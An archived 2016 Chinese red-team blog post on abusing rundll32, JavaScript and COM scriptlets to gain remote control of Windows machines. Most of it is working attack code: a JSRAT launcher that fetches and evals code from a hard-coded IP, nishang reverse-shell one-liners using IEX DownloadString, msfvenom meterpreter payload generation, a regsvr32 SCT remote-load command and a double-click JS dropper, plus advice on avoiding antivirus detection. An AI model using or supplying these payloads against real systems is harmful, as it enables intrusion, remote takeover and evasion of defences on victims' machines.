---
title: Javascript及COM脚本的进一步利用
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/Javascript_And_ComScript.html
published_at: '2016-05-25'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- Red Team
- Hack
- 半吊子程序猿
- web
summary: 0x00 优化JSRAT进一步优化的jsrat启动代码：1rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";document.write();h=new%20ActiveXObject("WinHttp.WinHttpRequest.5.1");w=new...
license: 版权归原作者所有
content_hash: sha256:990c9ac6f3d95bc929d63b28f71f89f6568ed2ddf045928c8a0624439d4bb8d3
---

> **原文标题**：Javascript及COM脚本的进一步利用
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/Javascript_And_ComScript.html>
> **发布日期**：2016-05-25 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 0x00 优化JSRAT

进一步优化的jsrat启动代码：

```accesslog
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";document.write();h=new%20ActiveXObject("WinHttp.WinHttpRequest.5.1");w=new%20ActiveXObject("WScript.Shell");try{v=w.RegRead("HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Internet%20Settings\\ProxyServer");try{q=v.split("=")[1].split(";")[0];h.SetProxy(2,q);}catch(e){h.SetProxy(2,v);}}finally{h.Open("GET","http://54.93.72.226:8080/connect",false);h.Send();B=h.ResponseText;eval(B)}
```

> 当客户端存在代理的时候，通过代理来进行链接。

多了注册表关键字，容易被杀，可以使用[WSC](https://evi1cg.github.io/archives/Run_JSRAT.html)方式来启动，将代码写到远程文件，执行如下命令：

```applescript
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";document.write();GetObject("script:https://url/script")
```

## 0x01 如何优雅的生成Rundll32代码

nishang作者写了一个脚本[Out-RundllCommand](https://raw.githubusercontent.com/samratashok/nishang/master/Execution/Out-RundllCommand.ps1)，可以很方便的生成代码。

如果想弹一个powershell的shell，可以这样来生成：

```lsl
Out-RundllCommand -Reverse -IPAddress 192.168.230.1 -Port 443
```

![1464142910312.png](./images/01.webp)

或者直接这样：

```armasm
powershell -nop -exec bypass -c "IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/samratashok/nishang/master/Execution/Out-RundllCommand.ps1');  Out-RundllCommand -Reverse -IPAddress 192.168.230.1 -Port 443"
```

如果要执行远程powershell脚本，可以这样：

```x86asm
Out-RundllCommand -PayloadURL http://192.168.230.1/Invoke-PowerShellUdp.ps1 -Arguments "Invoke-PowerShellUdp -Reverse -IPAddress 192.168.230.154 -Port 53"
```

## 0x02 获取meterpreter

生成ps1脚本：

```lsl
msfvenom -p windows/x64/meterpreter/reverse_https lhost=192.168.2.100 lport=8888 -f psh-reflection -o payload.ps1
```

将脚本放到服务器上，可以使用如下方式获取会话
1、生成命令：

```applescript
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";document.write();r=new%20ActiveXObject("WScript.Shell").run("powershell -w h -nologo -noprofile -ep bypass IEX ((New-Object Net.WebClient).DownloadString('http://192.168.2.100/payload.ps1'));",0,true);
```

2、生成SCT文件：

![1464144201772.png](./images/02.webp)

SCT内容如下：

```dust
<?XML version="1.0"?>
<scriptlet>
<registration
    progid="PoC"
    classid="{F0001111-0000-0000-0000-0000FEEDACDC}" >
  <!-- Proof Of Concept - Casey Smith @subTee -->
  <!--  License: BSD3-Clause -->
  <script language="JScript">
    <![CDATA[

      ps = 'powershell.exe -w h -nologo -noprofile -ep bypass ';
            c = "IEX ((New-Object Net.WebClient).DownloadString('http://192.168.2.100/payload.ps1'));";
            r = new ActiveXObject("WScript.Shell").Run(ps + c,0,true);

    ]]>
</script>
</registration>
</scriptlet>
```

将UpdateCheck.xml放到服务器上，执行以下命令即可：

```groovy
regsvr32.exe /u /n /s /i:http://192.168.2.100/UpdateCheck.xml scrobj.dll
```

3、生成js文件：

![1464144382756.png](./images/03.webp)

js文件内容如下：

```ini
ps = 'powershell.exe -w h -nologo -noprofile -ep bypass ';
c = "IEX ((New-Object Net.WebClient).DownloadString('http://192.168.2.100/payload.ps1'));";
r = new ActiveXObject("WScript.Shell").Run(ps + c,0,true);
```

双击则上线。
